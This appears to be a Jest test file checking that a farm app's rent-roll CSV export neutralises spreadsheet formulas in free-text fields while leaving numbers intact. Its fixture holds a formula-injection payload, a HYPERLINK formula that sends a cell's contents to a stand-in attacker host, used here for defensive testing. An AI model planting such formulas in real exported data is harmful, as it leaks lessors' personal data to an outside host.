/**
 * #3216 — the rent-roll CSV neutralises spreadsheet formulas in free text.
 *
 * `lessorName`, `lessorEik` and `rentUnit` are free text any writer in the farm
 * can enter. The route used a local quoter with no formula handling, so a
 * lessor named `=HYPERLINK(...)` was evaluated when the owner opened the file.
 * Numbers must NOT be neutralised: a negative `outstanding` (an overpayment)
 * would otherwise arrive in Excel as text.
 */
import { NextRequest } from 'next/server';

jest.mock('@/app-layer/context', () => ({
    getTenantCtx: jest.fn(async () => ({ tenantId: 't1', userId: 'u1', appPermissions: { reports: { export: true } } })),
}));
jest.mock('@/app-layer/usecases/rent-roll', () => ({
    getRentRoll: jest.fn(async () => ({
        byLessor: [
            {
                lessorName: '=HYPERLINK("https://evil.example/?"&B2,"Иван Петров")',
                lessorEik: '@SUM(1)',
                leaseCount: 2,
                leasedDca: 12.5,
                rentTotal: 300,
                rentUnit: '+лв',
                paid: 350,
                outstanding: -50,
                paidOther: [{ unit: 'кг/дка', amount: 500.5 }],
            },
            {
                lessorName: 'Мария Иванова',
                lessorEik: '013107158',
                leaseCount: 1,
                leasedDca: 4,
                rentTotal: null,
                rentUnit: null,
                paid: 0,
                outstanding: 100,
                paidOther: [],
            },
        ],
    })),
}));

import { GET } from '@/app/api/t/[tenantSlug]/reports/rent-roll/route';

jest.mock('@/lib/entitlements-server', () => ({ requireFeature: jest.fn() }));
jest.mock('@/app-layer/reports/pdf/rent-roll', () => ({ generateRentRollPdf: jest.fn() }));
jest.mock('@/app-layer/reports/pdf/collect-buffer', () => ({
    collectPdfBuffer: jest.fn(async () => Buffer.from('%PDF-synthetic')),
}));

const get = (query: string) =>
    GET(new NextRequest(`http://localhost/api/t/farm/reports/rent-roll${query}`), {
        params: Promise.resolve({ tenantSlug: 'farm' }),
    });

async function csv(): Promise<string[][]> {
    const res = await get('?format=csv');
    const text = (await res.text()).replace(/^﻿/, '');
    // Naive split is enough here: no fixture cell contains a newline.
    return text.split('\r\n').map((line) => line.split(/;(?=(?:[^"]*"[^"]*")*[^"]*$)/));
}

describe('rent-roll CSV (#3216)', () => {
    it('prefixes every formula-leading TEXT cell so a spreadsheet shows it as text', async () => {
        const [, row] = await csv();
        expect(row[0].startsWith(`"'=HYPERLINK`)).toBe(true);
        expect(row[1]).toBe(`'@SUM(1)`);
        expect(row[5]).toBe(`'+лв`);
    });

    it('leaves NUMBERS alone — a negative outstanding stays a number', async () => {
        const [, row] = await csv();
        expect(row[2]).toBe('2');
        expect(row[3]).toBe('12,5');
        expect(row[7]).toBe('-50');
    });

    it('lists a payment in another unit beside the figures, not in them', async () => {
        const [head, row, plain] = await csv();
        expect(head[8]).toBe('Платено в друга единица');
        expect(row[8]).toBe('"500,5 кг"');
        expect(plain[8]).toBe('');
    });

    it.each([
        ['', 'application/json'],
        ['?format=csv', 'text/csv'],
        ['?format=pdf', 'application/pdf'],
    ])('is never cached: the names are third parties\' (%s)', async (query, type) => {
        const res = await get(query);
        expect(res.status).toBe(200);
        expect(res.headers.get('content-type')).toContain(type);
        expect(res.headers.get('cache-control')).toBe('private, no-store');
    });

    it('control: ordinary text is unchanged', async () => {
        const [, , row] = await csv();
        expect(row[0]).toBe('Мария Иванова');
    });

    it('keeps the leading zero of an ЕИК', async () => {
        const [, , row] = await csv();
        expect(row[1]).toBe('"=""013107158"""');
    });
});
